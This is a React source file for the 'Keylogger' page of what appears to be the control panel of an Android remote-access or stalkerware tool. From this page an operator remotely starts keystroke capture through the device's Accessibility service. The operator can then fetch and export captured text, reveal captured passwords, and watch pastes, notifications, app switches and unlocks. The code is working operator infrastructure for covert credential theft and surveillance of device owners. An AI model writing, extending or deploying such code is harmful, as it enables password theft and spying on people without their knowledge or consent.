import { useState, useEffect, useCallback, useMemo, useRef, memo, useDeferredValue } from 'react';
import { useOutletContext } from 'react-router-dom';
import { useDeviceData } from '@/models/devices/hooks';
import type { DeviceOutletContext, KeystrokeEntry } from '@/shared/types';
import { useAutoFetch } from '@/hooks/useAutoFetch';
import { useRefreshShortcut } from '@/hooks/useRefreshShortcut';
import {
  DevicePageHeader,
  EmptyState,
  ErrorAlert,
  LoadingSkeleton,
  SectionCard,
} from '@/models/devices/components/shared';
import { DataActionsMenu } from '@/models/devices/components/DataActionsMenu';
import { buildDataActions } from '@/models/devices/components/data-actions';
import { useConfirm } from '@/components/ConfirmDialog';
import { Badge } from '@/components/ui/badge';
import { SearchInput } from '@/components/ui/search-input';
import { Tabs, TabsList, TabsTrigger } from '@/components/ui/tabs';
import { Select } from '@/components/ui/select';
import { Switch } from '@/components/ui/switch';
import { Label } from '@/components/ui/label';
import { cn, copyToClipboard } from '@/shared/utils';
import {
  Keyboard,
  Play,
  Square,
  RefreshCw,
  Lock,
  Unlock as UnlockIcon,
  Clipboard,
  Bell,
  AppWindow,
  MousePointerClick,
  Trash2,
  Eye,
  EyeOff,
  Copy,
  Check,
} from 'lucide-react';
import { getAdminSocket, onTypedEvent } from '@/lib/socket-client';
import type { Socket } from 'socket.io-client';
import { toast } from '@/components/ui/toast-store';

interface KeyloggerState {
  active: boolean;
  total: number;
  pending: number;
}

interface KeyloggerPayload {
  action: string;
  keystrokes?: KeystrokeEntry[];
  active?: boolean;
  total?: number;
  pending?: number;
  originalAction?: string;
  error?: string;
}

interface KeystrokeRow extends KeystrokeEntry {
  _id: number;
}

type EventVariant = 'default' | 'secondary' | 'destructive' | 'outline';

type BusyAction = 'start' | 'stop' | 'fetch' | 'clear';

const EVENT_FILTERS = [
  { value: '', label: 'All', icon: Keyboard },
  { value: 'text', label: 'Text', icon: Keyboard },
  { value: 'password', label: 'Passwords', icon: Lock },
  { value: 'screen_lock', label: 'Lock', icon: Lock },
  { value: 'screen_unlock', label: 'Unlock', icon: UnlockIcon },
  { value: 'screen_off', label: 'Screen Off', icon: Lock },
  { value: 'app_switch', label: 'App Switch', icon: AppWindow },
  { value: 'clipboard_paste', label: 'Paste', icon: Clipboard },
  { value: 'notification', label: 'Notifs', icon: Bell },
  { value: 'field_focus', label: 'Fields', icon: AppWindow },
  { value: 'click', label: 'Clicks', icon: MousePointerClick },
] as const;

const EVENT_BADGES: Record<string, { label: string; variant: EventVariant }> = {
  text: { label: 'TEXT', variant: 'secondary' },
  password: { label: 'PASSWORD', variant: 'destructive' },
  screen_lock: { label: 'LOCKED', variant: 'destructive' },
  screen_unlock: { label: 'UNLOCKED', variant: 'default' },
  screen_off: { label: 'SCREEN OFF', variant: 'outline' },
  app_switch: { label: 'APP SWITCH', variant: 'secondary' },
  clipboard_paste: { label: 'PASTE', variant: 'secondary' },
  notification: { label: 'NOTIF', variant: 'secondary' },
  field_focus: { label: 'FIELD', variant: 'outline' },
  click: { label: 'CLICK', variant: 'secondary' },
};

const InputType = {
  TYPE_NULL: 0x00000000,
  TYPE_CLASS_TEXT: 0x00000001,
  TYPE_CLASS_NUMBER: 0x00000002,
  TYPE_CLASS_PHONE: 0x00000003,
  TYPE_CLASS_DATETIME: 0x00000004,
  TYPE_TEXT_VARIATION_PASSWORD: 0x00000080,
  TYPE_TEXT_VARIATION_VISIBLE_PASSWORD: 0x00000090,
  TYPE_TEXT_VARIATION_WEB_PASSWORD: 0x000000a0,
  TYPE_TEXT_VARIATION_EMAIL_ADDRESS: 0x00000020,
  TYPE_TEXT_VARIATION_WEB_EMAIL_ADDRESS: 0x000000d0,
  TYPE_TEXT_VARIATION_URI: 0x00000010,
  TYPE_TEXT_VARIATION_POSTAL_ADDRESS: 0x00000070,
  TYPE_TEXT_VARIATION_FILTER: 0x00000040,
  TYPE_TEXT_VARIATION_PHONETIC: 0x000000c0,
  TYPE_DATETIME_VARIATION_DATE: 0x00000001,
  TYPE_DATETIME_VARIATION_TIME: 0x00000002,
} as const;

const TEXT_VARIATIONS: Array<[number, string, EventVariant]> = [
  [InputType.TYPE_TEXT_VARIATION_PASSWORD, 'PWD-FIELD', 'destructive'],
  [InputType.TYPE_TEXT_VARIATION_VISIBLE_PASSWORD, 'PWD-FIELD', 'destructive'],
  [InputType.TYPE_TEXT_VARIATION_WEB_PASSWORD, 'PWD-FIELD', 'destructive'],
  [InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS, 'EMAIL', 'default'],
  [InputType.TYPE_TEXT_VARIATION_WEB_EMAIL_ADDRESS, 'EMAIL', 'default'],
  [InputType.TYPE_TEXT_VARIATION_URI, 'URL', 'secondary'],
  [InputType.TYPE_TEXT_VARIATION_POSTAL_ADDRESS, 'ADDR', 'secondary'],
  [InputType.TYPE_TEXT_VARIATION_FILTER, 'FILTER', 'outline'],
  [InputType.TYPE_TEXT_VARIATION_PHONETIC, 'PHONETIC', 'outline'],
];

function decodeInputType(t: number | undefined): { label: string; variant: EventVariant } | null {
  if (!t) return null;
  const cls = t & 0x0000ffff;
  const varMask = t & 0x0000fff0;
  if (cls === InputType.TYPE_CLASS_TEXT) {
    for (const [mask, label, variant] of TEXT_VARIATIONS) {
      if (varMask === mask) return { label, variant };
    }
    return { label: 'TEXT', variant: 'outline' };
  }
  if (cls === InputType.TYPE_CLASS_NUMBER) return { label: 'NUMBER', variant: 'secondary' };
  if (cls === InputType.TYPE_CLASS_PHONE) return { label: 'PHONE', variant: 'default' };
  if (cls === InputType.TYPE_CLASS_DATETIME) {
    if (varMask === InputType.TYPE_DATETIME_VARIATION_DATE) return { label: 'DATE', variant: 'secondary' };
    if (varMask === InputType.TYPE_DATETIME_VARIATION_TIME) return { label: 'TIME', variant: 'secondary' };
    return { label: 'DATETIME', variant: 'secondary' };
  }
  return null;
}

function shortViewId(viewId: string | null | undefined): string | null {
  if (!viewId) return null;
  const idx = viewId.indexOf(':id/');
  if (idx >= 0) return viewId.substring(idx + 4);
  const slash = viewId.lastIndexOf('/');
  if (slash >= 0) return viewId.substring(slash + 1);
  return viewId;
}

function getDateLabel(ts: string | number): string {
  const d = new Date(typeof ts === 'string' ? parseInt(ts, 10) : ts);
  if (isNaN(d.getTime())) return 'Unknown';
  const today = new Date();
  const yesterday = new Date();
  yesterday.setDate(today.getDate() - 1);
  if (d.toDateString() === today.toDateString()) return 'Today';
  if (d.toDateString() === yesterday.toDateString()) return 'Yesterday';
  return d.toLocaleDateString();
}

function rowKey(k: KeystrokeEntry): string {
  return `${k.package ?? ''}|${k.keyText ?? ''}|${k.timestamp ?? 0}|${k.eventType ?? ''}`;
}

const CMD_TIMEOUT_MS = 15_000;
const MAX_ROWS = 5000;
const ERROR_TTL_MS = 8000;

export default function KeyloggerPage() {
  const { clientId, online } = useOutletContext<DeviceOutletContext>();

  const [filter, setFilter] = useState('');
  const [search, setSearch] = useState('');
  const deferredSearch = useDeferredValue(search);
  const [packageFilter, setPackageFilter] = useState('');
  const [showAllPasswords, setShowAllPasswords] = useState(false);
  const [revealedPasswords, setRevealedPasswords] = useState<ReadonlySet<number>>(new Set());
  const [copiedId, setCopiedId] = useState<number | null>(null);
  const [socketConnected, setSocketConnected] = useState(!!getAdminSocket()?.connected);
  const searchRef = useRef<HTMLInputElement>(null);

  const [busy, setBusy] = useState<Partial<Record<BusyAction, boolean>>>({});
  const [localError, setLocalError] = useState<string | null>(null);

  const idCounter = useRef(0);
  const mountedRef = useRef(true);
  const busyTimerRef = useRef<Partial<Record<string, ReturnType<typeof setTimeout> | null>>>({});
  const errorTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  const { confirm, dialog: confirmDialog } = useConfirm();

  useEffect(() => {
    mountedRef.current = true;
    return () => {
      mountedRef.current = false;
      Object.values(busyTimerRef.current).forEach((t) => t && clearTimeout(t));
      if (errorTimerRef.current) clearTimeout(errorTimerRef.current);
    };
  }, []);

  const showError = useCallback((msg: string) => {
    if (!mountedRef.current) return;
    setLocalError(msg);
    if (errorTimerRef.current) clearTimeout(errorTimerRef.current);
    errorTimerRef.current = setTimeout(() => {
      if (mountedRef.current) setLocalError(null);
      errorTimerRef.current = null;
    }, ERROR_TTL_MS);
  }, []);

  useEffect(() => {
    const s: Socket | null = getAdminSocket();
    const update = () => setSocketConnected(!!getAdminSocket()?.connected);
    update();
    const poll = setInterval(update, 2000);
    const onConn = () => setSocketConnected(true);
    const onDisc = () => setSocketConnected(false);
    if (s) {
      s.on('connect', onConn);
      s.on('disconnect', onDisc);
    }
    return () => {
      clearInterval(poll);
      if (s) {
        s.off('connect', onConn);
        s.off('disconnect', onDisc);
      }
    };
  }, []);

  const clearBusy = useCallback((...actions: BusyAction[]) => {
    setBusy((prev) => {
      if (actions.length === 0) return {};
      const next = { ...prev };
      for (const a of actions) delete next[a];
      return next;
    });
    for (const a of actions.length ? actions : (Object.keys(busyTimerRef.current) as BusyAction[])) {
      const t = busyTimerRef.current[a];
      if (t) {
        clearTimeout(t);
        busyTimerRef.current[a] = null;
      }
    }
  }, []);

  const { data, loading, error, lastUpdated, send, commandStatus, commandSummary } = useDeviceData<
    { keystrokes: KeystrokeRow[]; status: KeyloggerState },
    KeyloggerPayload
  >({
    clientId,
    page: 'keylogger',
    eventName: 'client:keylogger',
    extractSnapshot: (d) => {
      const st = d.status as { active?: boolean; total?: number; pending?: number } | null;
      const list = Array.isArray(d.list) ? (d.list as KeystrokeEntry[]) : [];
      return {
        keystrokes: list.map((k) => ({ ...k, _id: idCounter.current++ })),
        status: {
          active: st?.active === true,
          total: st?.total ?? 0,
          pending: st?.pending ?? 0,
        },
      };
    },
    initialValue: { keystrokes: [], status: { active: false, total: 0, pending: 0 } },
    skipRefreshOnActions: new Set(['start', 'stop', 'fetch', 'clear', 'status', 'batch']),
    reducer: (s, p) => {
      switch (p.action) {
        case 'batch': {
          if (!p.keystrokes) return s;
          const seen = new Set<string>();
          for (const row of s.keystrokes) {
            if (typeof row.dbId === 'number') seen.add(`id:${row.dbId}`);
            seen.add(rowKey(row));
          }
          const fresh = [...p.keystrokes]
            .reverse()
            .filter((k) => {
              if (typeof k.dbId === 'number' && seen.has(`id:${k.dbId}`)) return false;
              return !seen.has(rowKey(k));
            })
            .map((k) => ({ ...k, _id: idCounter.current++ }));
          const merged = [...fresh, ...s.keystrokes].slice(0, MAX_ROWS);
          return { ...s, keystrokes: merged };
        }
        case 'start':
          return { ...s, status: { ...s.status, active: p.active === true } };
        case 'stop':
          return { ...s, status: { ...s.status, active: false } };
        case 'status':
          return {
            ...s,
            status: {
              active: p.active === true,
              total: p.total ?? s.status.total,
              pending: p.pending ?? s.status.pending,
            },
          };
        case 'clear':
          return { ...s, keystrokes: [] };
        case 'fetch': {
          if (!p.keystrokes) return s;
          return {
            ...s,
            keystrokes: p.keystrokes.map((k) => ({ ...k, _id: idCounter.current++ })),
          };
        }
        default:
          return s;
      }
    },
  });

  const keystrokes = data.keystrokes;
  const status = data.status;
  const displayError = error || localError;

  useEffect(() => {
    if (!clientId || !online) return;
    send('keylogger', 'status').catch(() => {});
  }, [clientId, online, send]);

  useAutoFetch({
    hasData: keystrokes.length > 0,
    commandStatus,
    fetchFn: async () => {
      if (online) await send('keylogger', 'status').catch(() => {});
    },
  });

  useEffect(() => {
    const unsub = onTypedEvent('client:disconnect', (cid: string) => {
      if (cid !== clientId) return;
      clearBusy();
    });
    return unsub;
  }, [clientId, clearBusy]);

  useEffect(() => {
    const unsub = onTypedEvent(
      'client:connect',
      (cid: string) => {
        if (cid !== clientId) return;
        send('keylogger', 'status').catch(() => {});
      },
      clientId,
    );
    return unsub;
  }, [clientId, send]);

  useEffect(() => {
    const unsub = onTypedEvent(
      'client:keylogger',
      (cid: string, p: KeyloggerPayload) => {
        if (cid !== clientId) return;
        if (p.action === 'error' && p.error) {
          const ctx = p.originalAction ? ` (${p.originalAction})` : '';
          toast.error('Keylogger error', `${p.error}${ctx}`);
          showError(`${p.error}${ctx}`);
          clearBusy();
          return;
        }
        const resolved = p.action as BusyAction;
        if (['start', 'stop', 'fetch', 'clear'].includes(resolved)) clearBusy(resolved);
      },
      clientId,
    );
    return unsub;
  }, [clientId, showError, clearBusy]);

  const runCommand = useCallback(
    async (
      action: BusyAction,
      timeoutMs: number,
      opts: { confirmFirst?: boolean; fallbackStatus?: boolean; failMsg?: string; timeoutMsg?: string } = {},
    ) => {
      if (!clientId) return;
      if (opts.confirmFirst) {
        const ok = await confirm({
          title: 'Clear Keylogger Data',
          description: 'Clear all keystrokes on the device? This is irreversible.',
          confirmLabel: 'Clear',
          variant: 'destructive',
        });
        if (!ok) return;
      }
      setBusy((b) => ({ ...b, [action]: true }));
      const timer = setTimeout(() => {
        if (mountedRef.current) {
          clearBusy(action);
          showError(opts.timeoutMsg ?? 'Device did not respond. Try again.');
          if (opts.fallbackStatus) send('keylogger', 'status').catch(() => {});
        }
      }, timeoutMs);
      busyTimerRef.current[action] = timer;
      try {
        await send('keylogger', action);
      } catch (err: unknown) {
        const apiErr = (err as { response?: { data?: { error?: string } } })?.response?.data?.error;
        clearBusy(action);
        showError(apiErr || opts.failMsg || `Failed to ${action} keylogger`);
      }
    },
    [clientId, confirm, send, showError, clearBusy],
  );

  const startKeylogger = useCallback(
    () => runCommand('start', CMD_TIMEOUT_MS, {
      fallbackStatus: true,
      timeoutMsg: 'Device did not respond. The Accessibility service may not be enabled.',
      failMsg: 'Failed to send start command',
    }),
    [runCommand],
  );

  const stopKeylogger = useCallback(
    () => runCommand('stop', 10_000, { fallbackStatus: true, failMsg: 'Failed to stop keylogger' }),
    [runCommand],
  );

  const fetchKeylogger = useCallback(
    () => runCommand('fetch', CMD_TIMEOUT_MS, { failMsg: 'Failed to fetch' }),
    [runCommand],
  );

  const clearKeylogger = useCallback(
    () => runCommand('clear', 10_000, { confirmFirst: true, failMsg: 'Failed to clear data' }),
    [runCommand],
  );

  useRefreshShortcut(fetchKeylogger);

  const toggleReveal = useCallback((id: number) => {
    setRevealedPasswords((prev) => {
      const next = new Set(prev);
      if (next.has(id)) next.delete(id);
      else next.add(id);
      return next;
    });
  }, []);

  const copyRow = useCallback(
    async (text: string, id: number) => {
      const ok = await copyToClipboard(text);
      if (ok) {
        setCopiedId(id);
        setTimeout(() => {
          if (mountedRef.current) setCopiedId((c) => (c === id ? null : c));
        }, 1500);
      } else {
        showError('Failed to copy to clipboard');
      }
    },
    [showError],
  );

  const uniquePackages = useMemo(() => {
    const counts = new Map<string, number>();
    for (const k of keystrokes) {
      const p = k.package || 'unknown';
      counts.set(p, (counts.get(p) ?? 0) + 1);
    }
    return Array.from(counts.entries())
      .sort((a, b) => b[1] - a[1])
      .map(([pkg, count]) => ({ pkg, count }));
  }, [keystrokes]);

  const filtered = useMemo(() => {
    let list = keystrokes;
    if (filter) {
      if (filter === 'password') list = list.filter((k) => k.eventType === 'password' || k.isPassword);
      else list = list.filter((k) => k.eventType === filter);
    }
    if (packageFilter) list = list.filter((k) => (k.package || 'unknown') === packageFilter);
    const q = deferredSearch.trim().toLowerCase();
    if (q) {
      list = list.filter(
        (k) =>
          (k.keyText || '').toLowerCase().includes(q) ||
          (k.package || '').toLowerCase().includes(q) ||
          (k.viewId || '').toLowerCase().includes(q),
      );
    }
    return list;
  }, [keystrokes, filter, packageFilter, deferredSearch]);

  const groupedByDate = useMemo(() => {
    const groups: { date: string; entries: KeystrokeRow[] }[] = [];
    let current = '';
    for (const k of filtered) {
      const label = getDateLabel(k.timestamp ?? 0);
      if (label !== current) {
        current = label;
        groups.push({ date: label, entries: [k] });
      } else {
        groups[groups.length - 1].entries.push(k);
      }
    }
    return groups;
  }, [filtered]);

  const exportData = useMemo(
    () =>
      filtered.map((k) => ({
        timestamp: k.timestamp ? new Date(k.timestamp).toISOString() : '',
        package: k.package || '',
        eventType: k.eventType || 'text',
        keyText: k.keyText || '',
        isPassword: !!k.isPassword,
        inputType: k.inputType ?? 0,
        viewId: k.viewId ?? '',
      })),
    [filtered],
  );

  const dataActions = buildDataActions({
    data: exportData,
    exportPrefix: 'keylogger',
    onClear: clearKeylogger,
  });

  const isBusy = busy.start === true || busy.stop === true;
  const isFetching = busy.fetch === true;
  const isClearing = busy.clear === true;
  const canAct = online && socketConnected && !isBusy;

  const subtitleParts: string[] = [];
  if (status.total > 0) subtitleParts.push(`${status.total} total`);
  if (status.pending > 0) subtitleParts.push(`${status.pending} pending`);
  if (filtered.length !== keystrokes.length) subtitleParts.push(`${filtered.length} shown`);
  if (lastUpdated) subtitleParts.push(`updated ${new Date(lastUpdated).toLocaleTimeString()}`);
  const subtitle = subtitleParts.length
    ? subtitleParts.join(' · ')
    : 'Capture keystrokes, screen lock/unlock, app switches, clicks & notifications';

  useEffect(() => {
    const onKey = (e: KeyboardEvent) => {
      if (e.key === '/' && document.activeElement !== searchRef.current) {
        e.preventDefault();
        searchRef.current?.focus();
      }
    };
    window.addEventListener('keydown', onKey);
    return () => window.removeEventListener('keydown', onKey);
  }, []);

  if (loading && !keystrokes.length) return <LoadingSkeleton rows={6} />;

  return (
    <div className="space-y-5">
      <DevicePageHeader
        title="Keylogger"
        subtitle={subtitle}
        badge={
          !online
            ? { label: 'Device Offline', variant: 'destructive', dot: true }
            : !socketConnected
              ? { label: 'Socket Disconnected', variant: 'destructive', dot: true }
              : status.active
                ? { label: 'Live', variant: 'live', dot: true }
                : { label: 'Inactive', variant: 'warning', dot: true }
        }
        actions={[
          ...(status.active
            ? [
                {
                  label: 'Stop',
                  icon: Square,
                  onClick: stopKeylogger,
                  disabled: !canAct,
                  variant: 'destructive' as const,
                },
              ]
            : [
                { label: 'Start', icon: Play, onClick: startKeylogger, disabled: !canAct, variant: 'default' as const },
              ]),
          {
            label: 'Fetch',
            icon: RefreshCw,
            onClick: fetchKeylogger,
            disabled: !canAct || isFetching,
            variant: 'outline' as const,
          },
        ]}
        moreActions={
          <DataActionsMenu
            actions={[
              ...dataActions,
              {
                label: 'Clear All',
                icon: Trash2,
                onClick: clearKeylogger,
                variant: 'destructive' as const,
                disabled: !keystrokes.length || isClearing,
              },
            ]}
            disabled={isBusy || isFetching || isClearing}
            loadingLabel={isFetching ? 'Fetching' : isClearing ? 'Clearing' : null}
          />
        }
        refresh={fetchKeylogger}
        loading={isFetching}
        commandStatus={commandStatus}
        commandSummary={commandSummary}
      />

      {displayError && <ErrorAlert message={displayError} onRetry={fetchKeylogger} />}

      <SectionCard>
        <div className="flex flex-col gap-2 sm:flex-row">
          <SearchInput
            ref={searchRef}
            placeholder="Search"
            value={search}
            onChange={(e) => setSearch(e.target.value)}
            onClear={() => setSearch('')}
            containerClassName="flex-1"
            className="h-8 text-xs"
          />
          <Select
            value={packageFilter}
            onChange={(e) => setPackageFilter(e.target.value)}
            options={[
              { value: '', label: 'All packages' },
              ...uniquePackages.map(({ pkg, count }) => ({ value: pkg, label: `${pkg} (${count})` })),
            ]}
            className="h-8 min-w-[180px] text-xs sm:w-[200px]"
          />
          <div className="flex h-8 items-center gap-2 rounded-md border border-hairline bg-inset px-3">
            <Switch checked={showAllPasswords} onCheckedChange={setShowAllPasswords} size="sm" />
            <Label className="text-xs">
              {showAllPasswords ? (
                <>
                  <Eye className="mr-1 inline h-3 w-3" />
                  Showing
                </>
              ) : (
                <>
                  <EyeOff className="mr-1 inline h-3 w-3" />
                  Hidden
                </>
              )}{' '}
              Passwords
            </Label>
          </div>
        </div>
      </SectionCard>

      <Tabs className="overflow-x-auto">
        <TabsList variant="pill">
          {EVENT_FILTERS.map((f) => {
            const FIcon = f.icon;
            return (
              <TabsTrigger
                key={f.value || 'all'}
                variant="pill"
                active={filter === f.value}
                onClick={() => setFilter(f.value)}
              >
                <FIcon className="h-2.5 w-2.5" />
                {f.label}
              </TabsTrigger>
            );
          })}
        </TabsList>
      </Tabs>

      <SectionCard
        title={`Captured Events (${filtered.length}${filtered.length !== keystrokes.length ? ` of ${keystrokes.length}` : ''})`}
        icon={Keyboard}
      >
        <div className="max-h-[60vh] overflow-x-auto overflow-y-auto">
          {filtered.length === 0 ? (
            <EmptyState
              icon={Keyboard}
              title={
                !online
                  ? 'Device offline'
                  : !socketConnected
                    ? 'Socket disconnected'
                    : status.active
                      ? 'Listening for events…'
                      : search || filter || packageFilter
                        ? 'No events match your filters'
                        : 'No events captured'
              }
              description={
                status.active
                  ? 'Type on the device to see captures here.'
                  : !search && !filter && !packageFilter
                    ? 'Start the keylogger to begin capturing keystrokes.'
                    : undefined
              }
              action={
                !status.active && !search && !filter && !packageFilter
                  ? {
                      label: 'Start Keylogger',
                      onClick: startKeylogger,
                      disabled: !canAct,
                      loading: busy.start === true,
                    }
                  : undefined
              }
            />
          ) : (
            <div className="space-y-3">
              {groupedByDate.map((group, gi) => (
                <div key={`${group.date}-${gi}`}>
                  <div className="sticky top-0 z-10 border-b border-hairline bg-card py-1 text-[10px] font-semibold uppercase tracking-wider text-muted-foreground">
                    {group.date} · <span className="tabular-nums">{group.entries.length}</span>
                  </div>
                  <div className="mt-1 space-y-0.5">
                    {group.entries.map((k) => (
                      <KeystrokeItem
                        key={k._id}
                        k={k}
                        showAllPasswords={showAllPasswords}
                        isRevealed={revealedPasswords.has(k._id)}
                        copiedId={copiedId}
                        onToggleReveal={toggleReveal}
                        onCopyRow={copyRow}
                      />
                    ))}
                  </div>
                </div>
              ))}
            </div>
          )}
        </div>
      </SectionCard>
      {confirmDialog}
    </div>
  );
}

interface KeystrokeItemProps {
  k: KeystrokeRow;
  showAllPasswords: boolean;
  isRevealed: boolean;
  copiedId: number | null;
  onToggleReveal: (id: number) => void;
  onCopyRow: (text: string, id: number) => void;
}

const KeystrokeItem = memo(function KeystrokeItem({
  k,
  showAllPasswords,
  isRevealed,
  copiedId,
  onToggleReveal,
  onCopyRow,
}: KeystrokeItemProps) {
  const revealed = showAllPasswords || isRevealed;
  const badge = k.eventType ? EVENT_BADGES[k.eventType] : null;
  const displayText =
    k.isPassword && !revealed ? '•'.repeat(Math.min((k.keyText || '').length || 8, 12)) : k.keyText || '';
  const inputBadge = decodeInputType(k.inputType);
  const vid = shortViewId(k.viewId);

  return (
    <div className="group flex w-max min-w-full items-center gap-2 whitespace-nowrap rounded px-2 py-1.5 text-xs hover:bg-muted/50">
      <span className="w-16 shrink-0 font-mono text-[10px] tabular-nums text-muted-foreground">
        {k.timestamp
          ? new Date(k.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
          : ''}
      </span>
      <Badge variant="secondary" className="shrink-0 max-w-28 truncate text-[10px] font-mono" data-tooltip={k.package}>
        {k.package || 'unknown'}
      </Badge>
      {badge && (
        <Badge
          variant={badge.variant}
          className="shrink-0 text-[9px]"
          dot={badge.variant === 'destructive' || badge.variant === 'default'}
        >
          {badge.label}
        </Badge>
      )}
      {inputBadge && (
        <Badge
          variant={inputBadge.variant}
          className="shrink-0 border-dashed text-[9px]"
          data-tooltip={`InputType=0x${(k.inputType ?? 0).toString(16)}`}
        >
          {inputBadge.label}
        </Badge>
      )}
      {vid && (
        <span
          className="shrink-0 max-w-32 truncate font-mono text-[9px] text-muted-foreground/70"
          title={k.viewId ?? undefined}
        >
          #{vid}
        </span>
      )}
      <span className={cn('flex-1 font-mono', k.isPassword && 'font-bold text-destructive')}>
        {displayText}
      </span>
      {k.isPassword && (
        <button
          onClick={() => onToggleReveal(k._id)}
          className="shrink-0 rounded p-1 opacity-0 transition-opacity hover:bg-muted group-hover:opacity-100"
          data-tooltip={revealed ? 'Hide' : 'Reveal'}
          aria-label={revealed ? 'Hide password' : 'Reveal password'}
        >
          {revealed ? <EyeOff className="h-3 w-3 text-muted-foreground" /> : <Eye className="h-3 w-3 text-muted-foreground" />}
        </button>
      )}
      <button
        onClick={() => onCopyRow(k.keyText || '', k._id)}
        className="shrink-0 rounded p-1 opacity-0 transition-opacity hover:bg-muted group-hover:opacity-100"
        data-tooltip="Copy text"
        aria-label="Copy text"
      >
        {copiedId === k._id ? (
          <Check className="h-3 w-3 text-success" />
        ) : (
          <Copy className="h-3 w-3 text-muted-foreground" />
        )}
      </button>
    </div>
  );
});
